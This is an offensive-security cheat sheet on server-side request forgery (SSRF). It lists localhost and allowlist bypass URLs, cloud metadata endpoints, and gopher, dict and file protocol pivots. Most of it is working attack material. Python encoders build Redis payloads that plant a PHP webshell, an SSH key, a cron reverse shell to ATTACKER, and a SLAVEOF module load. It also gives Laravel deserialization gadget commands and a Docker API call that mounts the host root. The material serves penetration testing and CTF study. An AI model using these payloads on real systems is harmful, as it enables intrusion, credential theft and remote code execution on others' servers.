# SSRF

## Basics

```text
protocol://username:password@host:port/path?query#fragment
```

## Try

```text
http://127.0.0.1/
http://localhost/
http://[::1]/
http://169.254.169.254/latest/meta-data/
```

## Attack Surface

Do not only test obvious `url=` parameters:

- URL preview/link unfurler, avatar import, RSS/Atom import, webhook tester, backup/restore from URL.
- HTML-to-PDF, screenshot, Markdown/office renderer, image proxy/resizer, XML/SVG/PDF parser (see [XXE](xxe.md#ssrf)), or a server-side CSS preprocessor such as LESS `@import (inline) url(...)`.
- TLS front ends that route from client-controlled SNI, or Java services that fetch certificate AIA CA issuers (`-Dcom.sun.security.enableAIAcaIssuers=true`); see [Proxy Misconfigurations](#proxy-misconfigurations).
- OAuth/OIDC/SAML metadata or JWKS fetching, `.well-known` discovery, repository import.
- Host or path fragments that are assembled into a URL server-side; partial URLs are easy to miss.
- Headers dereferenced by analytics, link scanners, or logging integrations, especially `Referer`; also check callback/webhook URL fields.
- Any response difference, timing change, or DNS/HTTP callback when the response body is not reflected; see [Blind SSRF](#blind-ssrf).

## Localhost Bypass

```text
http://127.1/
http://127.0.1/
http://127.1.1.1/
http://0/
http://0.0.0.0/
http://127.127.127.127/
http://2130706433/
http://017700000001/
http://0x7f000001/
http://0177.0.0.1/
http://0x7f.0.0.1/
http://127.000.000.001/
http://[::]/
http://[::1]/
http://[0000::1]/
http://[::ffff:127.0.0.1]/
http://[::ffff:7f00:1]/
http://[0:0:0:0:0:ffff:127.0.0.1]/
http://localhost./
http://localhost.localdomain/
http://ip6-localhost/
http://ip6-loopback/
http://LOCALHOST/
```

- Any address in `127.0.0.0/8` is loopback, so `127.0.0.2`, `127.1.1.1`, and `127.127.127.127` reach the local host.
- `0.0.0.0` and `0` often route to localhost on Linux; behavior varies by client and OS.
- Short, octal, decimal, and hex IPv4 forms (`127.1`, `0177.0.0.1`, `2130706433`, `0x7f000001`) are accepted by permissive URL parsers. Not every HTTP client supports each form.
- IPv4-mapped IPv6 (`::ffff:127.0.0.1`, `::ffff:7f00:1`) reaches the same host; validators that only canonicalize IPv4 forms miss it.
- `*.localhost` is reserved for loopback (RFC 6761), and helper domains such as `localtest.me`, `localh.st`, and `lvh.me` resolve there; see [Domain Redirect](#domain-redirect).

## Hostname Bypass

```text
http://internal./
http://localhost./
http://127.0.0.1./
http://allowed.com./
http://allowed.com..ATTACKER/
http://allowed.com%2eATTACKER/
http://allowed.com%00.ATTACKER/
http://LOCALHOST/
http://LocalHost/
```

Trailing-dot hostnames are useful when validation blocks `internal` but the resolver still accepts `internal.`. Case variations and a trailing dot resolve the same hostname; embedded NUL/dot tricks depend on how both the validator and resolver handle them.

## Allowlist Bypass

Use when validation requires an allowed hostname rather than blocking localhost. These rely on the validator and HTTP client disagreeing about the host:

```text
https://expected-host:<password>@evil-host/
https://expected-host@evil-host/
https://evil-host#expected-host
https://evil-host?expected-host
https://expected-host.evil-host/
https://expected-host%2eevil-host/
https://expected-host%252eevil-host/
https://expected-host%00.evil-host/
```

- In `https://expected-host@evil-host/`, everything before `@` is userinfo; the request goes to `evil-host`. A validator that checks for `expected-host` in the string or prefix passes.
- Everything after `#` or `?` is fragment/query; the request host is still `evil-host`. A filter searching the whole URL for `expected-host` passes.
- `expected-host.evil-host` is a hostname you control whose text begins with the allowed name; naive prefix/substring checks pass.
- `%2e`/`%252e` target single vs double URL-decoding differences. A validator may see `expected-host%2eevil-host` while the HTTP client decodes it later.
- If the allowlist also permits an open redirect on `expected-host`, redirect the validated request to the internal target; see [Redirect Bypass](#redirect-bypass).
- Later path filters have the same decoding gaps: `http://127.0.0.1/%61dmin` or `%2561dmin` may become `/admin` after one or two decodes.
- If the validator actually parses the hostname into a proper allowlist comparison, these variants fail; move on to DNS rebinding, redirects, or metadata IP encodings.

## Parser Confusion

```text
http://127.0.0.1@evil.com/
http://evil.com#@127.0.0.1/
http://evil.com\@127.0.0.1/
http://127.0.0.1%5c@evil.com/
http://127.1.1.1:80\@127.2.2.2:80/
http://127.1.1.1:80\@@127.2.2.2:80/
http://127.1.1.1:80:\@@127.2.2.2:80/
http://127.1.1.1:80#\@127.2.2.2:80/
```

URL parsing differences are not limited to `@` and `#`:

```text
http://1.1.1.1 &@2.2.2.2# @3.3.3.3/
http://example.com\@evil.com/
http:127.0.0.1/
```

- `http://1.1.1.1 &@2.2.2.2# @3.3.3.3/`: current CPython `urlsplit`, `requests`, and urllib3 read the host as `2.2.2.2`, while other URL parsers have historically read `1.1.1.1` or `3.3.3.3`. Test the exact client used by the target.
- For `http://example.com\@evil.com/`, WHATWG-style parsers treat `\` as a path separator and read the host as `example.com`; CPython `urllib.parse.urlsplit(...).hostname` returns `evil.com`. Do not let two parsers disagree at a trust boundary.
- Some clients normalize a missing `//` after the scheme (`http:127.0.0.1/`) into a normal HTTP URL; others reject it.
- Old PHP `FILTER_VALIDATE_URL` versions accepted malformed hosts such as `http://test???test.com` and `0://evil.com:80;http://google.com:80/`; it checks URL syntax, not destination safety or a scheme allowlist.

## Redirect Bypass

```text
https://307.r3dir.me/--to/?url=http://localhost
https://trusted.example.com/redirect?next=http://127.0.0.1/admin
```

Test 301, 302, 303, 307, and 308 separately. 307/308 preserve method and body; many clients turn a POST into GET on 301/302/303. Check whether headers (including metadata headers) survive the redirect.

An attacker-controlled redirect can also change schemes or send raw bytes:

```http
HTTP/1.1 302 Found
Location: gopher://127.0.0.1:6379/_PING%0d%0a
```

Cross-scheme redirects only work if the HTTP client allows them; some clients follow `http` -> `https` but reject `gopher`, `file`, or `dict`. Redirects also bypass initial validation because the allowed host is checked before the client follows the `Location` header.

## Proxy Misconfigurations

A reverse proxy or TLS front end can be the SSRF sink itself when it derives the upstream from attacker-controlled path, authority, or SNI data:

```http
GET @evil.com/ HTTP/1.1
Host: target.com
```

- Flask apps that concatenate a base URL with the raw path (`get(SITE + path)`) can be turned into `https://allowed.example@evil.com/` by sending `@evil.com/` as the path.
- Similar path-concatenation bugs in Spring/other stacks may accept a leading `;` (`;@evil.com/`), and PHP's built-in server has accepted `*@0xa9fea9fe/` (dotless hex `169.254.169.254`).
- A reverse proxy that accepts absolute-form request lines (`GET http://127.0.0.1:8080/ HTTP/1.1`) and forwards them instead of rejecting or rewriting them is an open forward proxy; the request-line authority controls the destination and the response is fully returned.
- If the edge allows HTTP/2 `CONNECT` to arbitrary `:authority` targets (for example Envoy `allow_connect`, or Apache httpd with `mod_proxy_connect` and `mod_http2`), it can tunnel to internal TCP ports. Tools such as [HTTP2-CONNECT-Tunnel](https://github.com/fl0mb/HTTP2-CONNECT-Tunnel) automate probing.
- A TLS stream proxy configured with `proxy_pass $ssl_preread_server_name:443;` routes to whatever hostname the client sends in SNI:

```bash
openssl s_client -connect target.example:443 -servername internal.example
```

## Internal Targets

```text
http://127.0.0.1:80/
http://127.0.0.1:3000/admin
http://127.0.0.1:5000/debug
http://127.0.0.1:8000/openapi.json
http://127.0.0.1:8080/actuator/env
http://127.0.0.1:2375/version
http://127.0.0.1:6379/
http://127.0.0.1:11211/
```

## Cloud Metadata

```http
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600

GET http://169.254.169.254/latest/meta-data/
X-aws-ec2-metadata-token: <token>
```

```text
http://169.254.169.254/latest/meta-data/
http://[fd00:ec2::254]/latest/meta-data/
http://169.254.170.2/<AWS_CONTAINER_CREDENTIALS_RELATIVE_URI>
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://100.100.100.200/latest/meta-data/
http://192.0.0.192/latest/meta-data/
```

- Provider headers are mandatory on GCP (`Metadata-Flavor: Google`), Azure (`Metadata: true`), and OCI (`Authorization: Bearer Oracle`). ECS task metadata on `169.254.170.2` usually needs no token. If the SSRF sink cannot set headers, plain GET only reaches providers that do not require them.
- IMDSv2 requires a `PUT` to `/latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds`; then send the returned token in `X-aws-ec2-metadata-token`. If only GET is possible, look for another sink that forwards method and headers.
- `192.0.0.192/latest/meta-data/` is the legacy Oracle Cloud metadata endpoint; current OCI uses `169.254.169.254/opc/v2/` with `Authorization: Bearer Oracle`.
- The encoded IP forms from [Localhost Bypass](#localhost-bypass) also apply to metadata IPs: `http://2852039166/`, `http://0xA9FEA9FE/`, `http://0251.0376.0251.0376/`, and `http://[::ffff:a9fe:a9fe]/` all target `169.254.169.254` in permissive clients.
- Static helper domains such as `http://169.254.169.254.nip.io/latest/meta-data/` resolve to the same IP; they do not defeat DNS pinning or rebinding checks by themselves.
- See [Cloud / Metadata](../cloud/metadata.md) for provider paths, token flows, ECS/EKS, and credential use.

## Protocol Pivots

Supported schemes vary by HTTP client and language runtime. Probe each scheme for callbacks or distinct errors; `file` and PHP wrappers only apply to file-capable sinks.

```text
http://127.0.0.1:80/
https://127.0.0.1:443/
file:///etc/passwd
file:///proc/self/environ
file:///proc/self/cmdline
file:///C:/Windows/win.ini
file://\/\/etc/passwd
gopher://127.0.0.1:80/_GET%20/admin%20HTTP/1.1%0d%0aHost:%20localhost%0d%0a%0d%0a
dict://127.0.0.1:6379/info
ldap://127.0.0.1:389/
tftp://127.0.0.1:69/test
sftp://127.0.0.1:22/
ftp://127.0.0.1:21/
netdoc:///etc/passwd
jar:http://127.0.0.1/archive.jar!/META-INF/MANIFEST.MF
jar:file:///app/app.jar!/BOOT-INF/classes/application.properties
php://filter/convert.base64-encode/resource=/flag.txt
```

- `file://` turns SSRF into local file read when the scheme is allowed (`file:///etc/passwd`, `/proc/self/environ`, `/proc/self/cmdline`, Windows ini files). `/proc/self/environ` can leak app secrets or credentials. On Windows, a UNC path or `file://ATTACKER/share` accepted by the client may trigger SMB and leak NetNTLM to a listener such as Responder. For PHP file functions, see [LFI](lfi.md) and [PHP wrappers](php.md#wrappers).
- `netdoc:` is a legacy Java URL handler and `jar:` is a current one. They are often blind, but useful when `http` is filtered or for triggering file/network fetches. `jar:` expects a `!/` entry inside an archive.
- `gopher://` gives raw TCP control if the path after `/_` is URL-decoded and sent. Use it for Redis, Memcached, SMTP, FastCGI, HTTP requests with custom headers, and other line/binary protocols.
- `dict://` sends a small set of lines (`CLIENT`, the path command, `QUIT`); it is covered below for Redis and is useful when `gopher` is blocked.
- `tftp://` is UDP and depends on client support; `ldap://`, `sftp://`, and `ftp://` mostly confirm reachability or trigger protocol-specific behavior.
- `php://filter` and other PHP wrappers only apply when the server-side fetch goes through PHP file functions; otherwise use local file, `file://`, or XXE-style wrappers.

## Gopher Payload Builder

`gopher://host:port/_<data>` sends `<data>` bytes to the socket. Encode CRLF as `%0d%0a` and URL-encode everything else that would change URL parsing:

```python
from urllib.parse import quote

def gopher(host, port, data):
    if isinstance(data, str):
        data = data.encode()
    return f"gopher://{host}:{port}/_" + quote(data, safe="")

raw = (
    "GET /admin HTTP/1.1\r\n"
    "Host: localhost\r\n"
    "Metadata-Flavor: Google\r\n"
    "Connection: close\r\n\r\n"
)
print(gopher("metadata.google.internal", 80, raw))
```

Use this for arbitrary HTTP requests (custom method, `Host`, auth or metadata headers, body) when the SSRF sink follows `gopher://`. For binary protocols such as FastCGI, MySQL, PostgreSQL, or Redis RESP, generate exact bytes with Gopherus/SSRFmap or a small script instead of hand-encoding quoted arguments.

## Redis via gopher

```text
gopher://127.0.0.1:6379/_%2a1%0d%0a%244%0d%0aINFO%0d%0a
```

Targets:

```text
redis://127.0.0.1:6379
gopher://127.0.0.1:6379/_
dict://127.0.0.1:6379/info
http://127.0.0.1:6379/
http://redis:6379/
```

Quick Redis probes:

```text
INFO
PING
CONFIG GET dir
CONFIG GET dbfilename
KEYS *
SCAN 0
GET flag
HGETALL flag
LRANGE flag 0 -1
```

Write webshell when Redis can write into webroot:

```text
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET x "<?php system($_GET[0]); ?>"
SAVE
```

Encode Redis commands for gopher:

```python
from urllib.parse import quote

cmds = [
    'CONFIG SET dir /var/www/html',
    'CONFIG SET dbfilename shell.php',
    'SET x "<?php system($_GET[0]); ?>"',
    'SAVE',
]

raw = ''
for cmd in cmds:
    parts = cmd.split(' ')
    raw += f"*{len(parts)}\r\n"
    for p in parts:
        raw += f"${len(p)}\r\n{p}\r\n"

print("gopher://127.0.0.1:6379/_" + quote(raw))
```

Reusable RESP encoder:

```python
from urllib.parse import quote

def resp(*parts):
    out = f"*{len(parts)}\r\n"
    for p in parts:
        if isinstance(p, str):
            p = p.encode()
        out += f"${len(p)}\r\n" + p.decode("latin-1") + "\r\n"
    return out

raw = "".join([
    resp("PING"),
    resp("INFO"),
])

print("gopher://127.0.0.1:6379/_" + quote(raw, safe=""))
```

## Redis via dict

`dict://` is not raw TCP. With curl/libcurl it sends:

```text
CLIENT libcurl VERSION
COMMAND_FROM_URL_PATH
QUIT
```

Redis errors on the first `CLIENT libcurl ...` line, then still processes the command from the path. This usually means one Redis command per SSRF request. Use gopher for multi-command RESP; use dict when gopher is blocked and one command per request is enough.

Examples:

```text
dict://127.0.0.1:6379/INFO
dict://127.0.0.1:6379/PING
dict://127.0.0.1:6379/CONFIG%20GET%20dir
dict://127.0.0.1:6379/GET%20flag
dict://127.0.0.1:6379/HGETALL%20flag
```

Curl also turns `:` into spaces for DICT paths, which is handy when spaces are filtered:

```text
dict://127.0.0.1:6379/CONFIG:GET:dir
dict://127.0.0.1:6379/SET:x:pwned
dict://127.0.0.1:6379/GET:x
```

For values with spaces/special chars, wrap that Redis argument in double quotes (escaping `\` and `"`) and URL-encode the whole inline command:

```python
from urllib.parse import quote

def dict_redis(cmd):
    return "dict://127.0.0.1:6379/" + quote(cmd, safe="")

print(dict_redis("SET x pwned"))
print(dict_redis('SET shell "<?php system($_GET[0]); ?>"'))
```

Webshell with several SSRF requests:

```text
dict://127.0.0.1:6379/CONFIG%20SET%20dir%20/var/www/html
dict://127.0.0.1:6379/CONFIG%20SET%20dbfilename%20shell.php
dict://127.0.0.1:6379/SET%20x%20%22%3C%3Fphp%20system%28%24_GET%5B0%5D%29%3B%20%3F%3E%22
dict://127.0.0.1:6379/SAVE
```

If the challenge expects a base64 URL parameter, base64 the full dict URL:

```python
import base64
from urllib.parse import quote

url = "dict://127.0.0.1:6379/" + quote("GET flag", safe="")
print(base64.b64encode(url.encode()).decode())
```

When the value is a large JSON/job payload, do not fight one giant `RPUSH queue JSON` by hand. Stage the value into a temporary Redis key with multiple `APPEND` requests, then atomically push the temp value into the queue with one `EVAL`.

```python
from urllib.parse import quote

def redis_inline_arg(s):
    # Redis inline protocol double-quoted string; handles JSON, Lua, and quotes.
    return '"' + (
        s.replace("\\", "\\\\")
        .replace('"', '\\"')
        .replace("\r", "\\r")
        .replace("\n", "\\n")
    ) + '"'

def dict_cmd(*argv):
    def arg(a):
        plain = bool(a) and all(ch.isalnum() or ch in "_.:/-" for ch in a)
        return a if plain else redis_inline_arg(a)
    return "dict://127.0.0.1:6379/" + quote(" ".join(arg(a) for a in argv), safe="")

def dict_push_large(list_key, value, tmp="ssrf:tmp", chunk=700):
    urls = [dict_cmd("DEL", tmp)]
    for i in range(0, len(value), chunk):
        urls.append(dict_cmd("APPEND", tmp, value[i:i+chunk]))
    # RPUSH mirrors Laravel's default queue push; switch to LPUSH if the target worker reads the other end.
    lua = "redis.call('rpush',KEYS[1],redis.call('get',KEYS[2]));redis.call('del',KEYS[2]);return 1"
    urls.append(dict_cmd("EVAL", lua, "2", list_key, tmp))
    return urls

job_json = '{"uuid":"...","job":"...","data":{"command":"SERIALIZED_PHP_OBJECT"}}'
for u in dict_push_large("queues:default", job_json):
    print(u)
```

## Redis via HTTP CRLF

Sometimes gopher is blocked, but the SSRF sink allows `http://127.0.0.1:6379/...` and decodes `%0d%0a` in the path before sending the request. Redis accepts inline commands line by line, so the first HTTP line may error, then injected Redis commands still run.

Shape:

```text
http://127.0.0.1:6379/%0d%0aPING%0d%0aQUIT%0d%0a
http://127.0.0.1:6379/%0d%0aSET%20x%20pwned%0d%0aGET%20x%0d%0aQUIT%0d%0a
```

If spaces are blocked:

```text
http://127.0.0.1:6379/%0d%0aSET%09x%09pwned%0d%0aQUIT%0d%0a
http://127.0.0.1:6379/%0aSET%20x%20pwned%0aQUIT%0a
```

HTTP inline encoder:

```python
from urllib.parse import quote

cmds = [
    "PING",
    "SET x pwned",
    "GET x",
    "QUIT",
]

payload = "\r\n" + "\r\n".join(cmds) + "\r\n"
print("http://127.0.0.1:6379/" + quote(payload, safe=""))
```

If the challenge says the URL is base64-encoded before fetch, base64 the final URL, not only the Redis payload:

```python
import base64
from urllib.parse import quote

payload = "\r\nSET x pwned\r\nGET x\r\nQUIT\r\n"
url = "http://127.0.0.1:6379/" + quote(payload, safe="")
print(base64.b64encode(url.encode()).decode())
```

Try double-encoding if the first layer decodes once before validation:

```text
%250d%250aSET%2520x%2520pwned%250d%250aQUIT%250d%250a
```

## Redis Write Pivots

Webshell:

```text
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET x "<?php system($_GET[0]); ?>"
SAVE
```

SSH key:

```text
CONFIG SET dir /root/.ssh
CONFIG SET dbfilename authorized_keys
SET x "\n\nssh-rsa AAAA... attacker\n\n"
SAVE
```

Cron:

```text
CONFIG SET dir /var/spool/cron
CONFIG SET dbfilename root
SET x "\n* * * * * bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'\n"
SAVE
```

Replica/module RCE when Redis can reach your server and modules are allowed:

```text
SLAVEOF ATTACKER 6379
CONFIG SET dir /tmp
CONFIG SET dbfilename exp.so
MODULE LOAD /tmp/exp.so
```

## Redis App-Consumed Gadgets

Use this when Redis is not writable to a useful filesystem path, but a worker consumes Redis data. The Redis bug is only delivery; the RCE primitive is the app's queue/session/cache deserializer.

Common targets:

```text
Laravel queue worker: queues:default, laravel_queues:default, QUEUE_PREFIX:queues:default
PHP sessions/cache: keys containing session, cache, laravel_cache
Python workers: rq:queue:*, celery, pickle/base64 blobs
Node workers: bull:* / bullmq:* jobs with JSON command handlers
Sidekiq/Rails: queue:* JSON jobs, signed/encrypted payloads may need app secrets
```

Enumeration through SSRF:

```text
KEYS *queue*
KEYS *session*
KEYS *cache*
LRANGE queues:default 0 -1
TYPE KEY
GET KEY
HGETALL KEY
```

Laravel/PHP queue pattern:

```text
1. Pull one real queue item with LRANGE so you preserve the exact JSON schema.
2. Check composer.lock/vendor versions and choose a matching PHPGGC gadget.
3. Replace only the serialized command/object field; keep queue metadata believable.
4. Push to the same list end the worker pops from: Laravel's default queue uses LPOP, so push with RPUSH. Custom workers may reverse this.
5. If the worker blocks on queues:default:notify (newer Laravel with blocking pop), also RPUSH 1 to that notify list after pushing the job.
6. Wait for the worker, or trigger queue:work / schedule / webhook if the app exposes it.
```

PHPGGC:

```bash
git clone https://github.com/ambionics/phpggc
cd phpggc
php phpggc -l Laravel
php phpggc Laravel/RCE1 system 'id'
php phpggc Laravel/RCE1 system 'cat /flag* > public/flag.txt'
```

Laravel queue JSON is version/app specific, so copy the shape from Redis instead of using a fixed template. The important field is usually under `data.command`; it may be a raw PHP serialized object, or an encrypted Laravel envelope if the job is encrypted. If it is encrypted, look for `APP_KEY` through LFI, `.env`, config leaks, debug pages, backups, or source.

Dict delivery for Laravel queues:

```text
# Small job: escape inner JSON quotes as \" and URL-encode, or use the helper below:
dict://127.0.0.1:6379/RPUSH%20queues%3Adefault%20%22%7B%5C%22uuid%5C%22%3A%5C%22...%5C%22%7D%22

# Large or quote-heavy job:
Use the APPEND + EVAL staging snippet from Redis via dict.
```

Do not confuse this with PHP-CGI/FastCGI. PHP-CGI/FastCGI is a separate SSRF pivot to a PHP interpreter port/socket. Redis queue exploitation needs a PHP POP gadget because the Laravel/PHP worker unserializes attacker-controlled queue data.

Reality checks:

```text
Redis protected-mode may block non-loopback clients, but SSRF from localhost can bypass that.
AUTH/requirepass needs credentials unless app has them in config/env.
CONFIG may be disabled/renamed on hardened Redis.
Webshell only works if Redis can write into a served PHP directory.
Cron/SSH pivots depend on Redis user permissions.
HTTP CRLF works only if the SSRF client does not reject or normalize CRLF.
```

## PHP-FPM / FastCGI

FastCGI commonly listens on TCP 9000/9001 or a Unix socket:

```text
127.0.0.1:9000
127.0.0.1:9001
/run/php/php-fpm.sock
/var/run/php/php-fpm.sock
```

If the SSRF client supports `gopher://`, TCP 9000 is the easiest target. Generate FastCGI records with Gopherus:

```bash
python2 gopherus.py --exploit fastcgi
```

Provide an existing `.php` script path for `SCRIPT_FILENAME` (Gopherus payloads commonly use `/usr/share/php/PEAR.php`; replace it with a file that exists on the target, such as `/var/www/html/index.php`). The payload uses `PHP_VALUE` and the request body to prepend or execute PHP. Full FastCGI request shapes, `PHP_VALUE`/`PHP_ADMIN_VALUE`, `disable_functions` caveats, and `.user.ini` chains are documented under [PHP-FPM / FastCGI](php.md#php-fpm--fastcgi).

Unix sockets are not reachable with a normal HTTP client; use a code-execution/file primitive that can open the socket (see the PHP page) or find the TCP listener.

## Memcached

Memcached (11211) accepts CRLF-terminated text commands and is a common gopher target:

```text
gopher://127.0.0.1:11211/_stats%0d%0a
gopher://127.0.0.1:11211/_stats%20items%0d%0a
gopher://127.0.0.1:11211/_stats%20cachedump%201%200%0d%0a
gopher://127.0.0.1:11211/_get%20KEY%0d%0a
```

- `stats items` lists slab classes; use a class id from that output with `stats cachedump <class> <limit>` (some versions disable or limit cachedump).
- `get KEY` reads cached values. Look for cached sessions, serialized objects, JWTs, or app configuration.
- If the app deserializes values read from cache, Gopherus can write serialized payloads: `python2 gopherus.py --exploit phpmemcache`, `pymemcache`, `rbmemcache`, or `dmpmemcache`. See [Deserialization](deserialization.md).

## SMTP And Other Protocol Pivots

SMTP (25/587/2525) is line-based; a raw connect may leak an internal hostname in the `220` banner, and Gopherus (`--exploit smtp`) builds a send-mail sequence.

```python
mail = (
    "HELO localhost\r\n"
    "MAIL FROM:<attacker@example.com>\r\n"
    "RCPT TO:<victim@example.com>\r\n"
    "DATA\r\n"
    "Subject: test\r\n\r\nhello\r\n.\r\nQUIT\r\n"
)
print(gopher("127.0.0.1", 25, mail))
```

Other internal protocol targets:

```text
MySQL 3306        Gopherus --exploit mysql       (passwordless account)
PostgreSQL 5432   Gopherus --exploit postgresql
Zabbix 10050      Gopherus --exploit zabbix       (remote commands enabled)
Java RMI          remote-method-guesser --ssrf --gopher
uWSGI 8000        gopher UWSGI_FILE payloads (PayloadsAllTheThings advanced)
Tomcat manager    SSRFmap -m tomcat
```

For MySQL/PostgreSQL handshakes and binary framing, use the generator output verbatim and URL-encode binary bytes; do not replace them with plain text. Some targets require authentication, so an unauthenticated SSRF only reaches misconfigured or passwordless services.

## Tools

### Gopherus

https://github.com/tarunkant/Gopherus

```bash
git clone https://github.com/tarunkant/Gopherus
cd Gopherus
python2 gopherus.py --exploit redis
python2 gopherus.py --exploit fastcgi
python2 gopherus.py --exploit mysql
python2 gopherus.py --exploit postgresql
python2 gopherus.py --exploit zabbix
python2 gopherus.py --exploit smtp
python2 gopherus.py --exploit pymemcache
python2 gopherus.py --exploit phpmemcache
python2 gopherus.py --exploit rbmemcache
python2 gopherus.py --exploit dmpmemcache
```

Gopherus is a legacy Python 2 tool; use its output as a byte template. Decode/re-encode the payload if the challenge base64-encodes URLs, decodes once before fetching, or blocks `%0d%0a`.

### SSRFmap

https://github.com/swisskyrepo/SSRFmap

```bash
git clone https://github.com/swisskyrepo/SSRFmap
cd SSRFmap
uv sync --frozen
uv run python ssrfmap.py --help

# -r is a raw request file; -p can be a body/query parameter or a header name.
uv run python ssrfmap.py -r request.txt -p url -m readfiles,portscan
uv run python ssrfmap.py -r request.txt -p X-Custom-Header -m networkscan,docker
```

Useful `-m` modules include `portscan`, `networkscan`, `readfiles`, `aws`, `gce`, `digitalocean`, `alibaba`, `docker`, `redis`, `memcache`, `fastcgi`, `mysql`, `postgres`, `smtp`, `tomcat`, `github`, `zabbix`, `axfr`, `socksproxy`, and `smbhash`. Some modules need extra options such as `--lhost`, `--lport`, `--ldomain`, or `--rfiles`; inspect `--help` and the module source before firing at a live target.

### Other helpers

- [remote-method-guesser](https://github.com/qtc-de/remote-method-guesser) generates gopher SSRF payloads for Java RMI (`--ssrf --gopher`).
- [SSRF Proxy](https://github.com/bcoles/ssrf_proxy) tunnels HTTP traffic through a blind SSRF.
- [r3dir](https://github.com/Horlad/r3dir) provides redirect endpoints for filter bypass testing.
- [assetnote/blind-ssrf-chains](https://github.com/assetnote/blind-ssrf-chains) catalogs chains for internal services.

## Admin Panels / Internal Services

| Service | Typical port | Probe paths |
| --- | --- | --- |
| Elasticsearch | 9200 | `/`, `/_cat/indices?v`, `/_search?pretty` |
| Solr | 8983 | `/solr/admin/cores?wt=json`, `/solr/admin/info/system?wt=json` |
| RabbitMQ management | 15672 | `/api/overview`, `/api/queues`, `/` |
| Spring Boot Actuator | 8080 | `/actuator`, `/actuator/env`, `/actuator/heapdump` |
| etcd | 2379 | `/version`, `/v2/keys/?recursive=true` (v2 API) |
| Consul | 8500 | `/v1/agent/self`, `/v1/catalog/services`, `/v1/kv/?recurse` |
| Jenkins | 8080 | `/api/json`, `/script` (admin/auth required) |
| Kubernetes kubelet | 10255 | `/pods`, `/runningpods/` (read-only port if enabled) |
| Flask/Werkzeug debug | 5000 | `/console` (debug PIN required) |
| Docker API | 2375 | `/version`, `/containers/json?all=1`, `/images/json` |

Some services need POST, JSON, auth, or CSRF tokens; if the SSRF sink controls method/body, use gopher or request forwarding. RabbitMQ management's default credentials are `guest` / `guest` and only work from loopback in default configs, which is exactly where SSRF runs. If the sink accepts URL userinfo, send:

```text
http://<user>:<password>@127.0.0.1:15672/api/overview
```

Even when unauthorized, error pages and version headers fingerprint internal services.

## Docker / Compose

```text
http://internal:5001/
http://api:8080/actuator/env
http://redis:6379/
http://db:5432/
http://host.docker.internal:5001/
http://172.17.0.1:5001/
http://SERVICE:PORT/
http://PROJECT-SERVICE-1:PORT/
```

Compose service names and container hostnames resolve on the internal bridge network. Try common names (`db`, `mysql`, `postgres`, `redis`, `memcached`, `elasticsearch`, `rabbitmq`, `admin`, `backend`) and the app's own source/config for exact names.

Unauthenticated Docker Engine API on TCP 2375 is a common RCE pivot:

```text
http://127.0.0.1:2375/version
http://127.0.0.1:2375/info
http://127.0.0.1:2375/containers/json?all=1
http://127.0.0.1:2375/containers/<id>/json
http://127.0.0.1:2375/images/json
```

If the sink can send POST with JSON (or via gopher), create a container with the host root mounted, then start it:

```json
{"Image":"alpine","Cmd":["sh","-c","id > /host/tmp/pwned"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}
```

```text
POST /containers/create?name=ssrf
Content-Type: application/json
<json body>

POST /containers/ssrf/start
```

Use an image listed by `/images/json`; otherwise `POST /images/create?fromImage=alpine` may pull one if outbound registry access exists. Read command output through `/containers/ssrf/logs?stdout=1&stderr=1` or write it to a web-served path on the host. A Unix socket such as `/var/run/docker.sock` is not reachable through generic HTTP SSRF; it needs a local socket/file primitive or code execution.

## Blind SSRF

Use when the server-side response is not returned to you. A DNS lookup proves server-side resolution; it does not prove the HTTP request was allowed out.

1. Fire a unique HTTP and HTTPS URL to Interactsh/Burp Collaborator. Check DNS and HTTP interactions separately; also try a redirect and alternate schemes.
2. DNS-only: outbound HTTP is filtered or not followed. Test parser bypasses, `file://`/`gopher://`/`dict://`, redirects, and timing across internal ports.
3. HTTP callback: you control the response body, headers, and status. Use it to inspect the sink's User-Agent, source IP, header forwarding, redirect-following, and scheme support; then pivot to an internal service.
4. Port/host discovery: compare connection errors, response times, TLS behavior, and callback timing for open vs closed/filtered ports. Repeat requests because slow ports can look like timing jitter.
5. Check for reflected backend output in error pages, debug output, PDFs, thumbnails, previews, caches, or logs even when the normal response does not include it.

Server-side HTML-to-PDF/screenshot renderers are useful blind SSRF gadgets. If you control HTML they render, embed internal resources:

```html
<img src="http://127.0.0.1:8080/healthz">
<link rel="stylesheet" href="http://10.0.0.5/admin">
```

Libraries such as TCPDF and html2pdf fetch `<img>` and stylesheet URLs server-side, and may fetch each resource multiple times; timing and generated PDF/error output can reveal internal ports. The same idea applies to Markdown/HTML preview, SVG, RSS, and XML parsers (see [XXE](xxe.md#ssrf)).

Analytics or link-scanner integrations may dereference URLs in headers. Try a request to the target with `Referer: http://ATTACKER/` and watch for a callback. Open redirects on allowlisted domains are another common blind-SSRF pivot.

## Callback Tools

Interactsh: https://github.com/projectdiscovery/interactsh

```bash
interactsh-client

# Put the generated domain into the SSRF sink.
http://TARGET/fetch?url=http://GENERATED.oast.pro/
http://TARGET/fetch?url=http://redis-6379.GENERATED.oast.pro/
```

Burp Collaborator works the same way: generate a Collaborator domain, send it through the sink, then check DNS and HTTP interactions. DNS-only callback is still useful because many SSRF clients resolve the host even when the outbound HTTP request is blocked.

## Domain Redirect

These DNS helpers resolve to loopback; use them directly as hostnames in the SSRF sink rather than expecting an HTTP redirect:

| Domain | Resolves To |
| --- | --- |
| localtest.me | `127.0.0.1`, `::1` |
| localh.st | `127.0.0.1`, `::1` |
| lvh.me | `127.0.0.1` |
| spoofed.[BURP_COLLABORATOR] | `127.0.0.1` |
| spoofed.redacted.oastify.com | `127.0.0.1` |
| company.127.0.0.1.nip.io | `127.0.0.1` |

## DNS Rebinding

SSRF allowlists often resolve the hostname once, approve the IP, then hand the hostname to an HTTP client that resolves it again. An attacker-controlled DNS server can answer with a public IP during validation and an internal IP during the actual request. The same primitive works in a browser: keep the attacker hostname as the origin, serve the payload from the public IP, then rebind that hostname to an internal IP and fetch it same-origin.

```text
http://7f000001.0a000001.rbndr.us:8080/
http://7f000001.a9fea9fe.rbndr.us/latest/meta-data/
http://make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms/
http://make-1.2.3.4-rebindfor10s-127.0.0.1-rr.1u.ms/
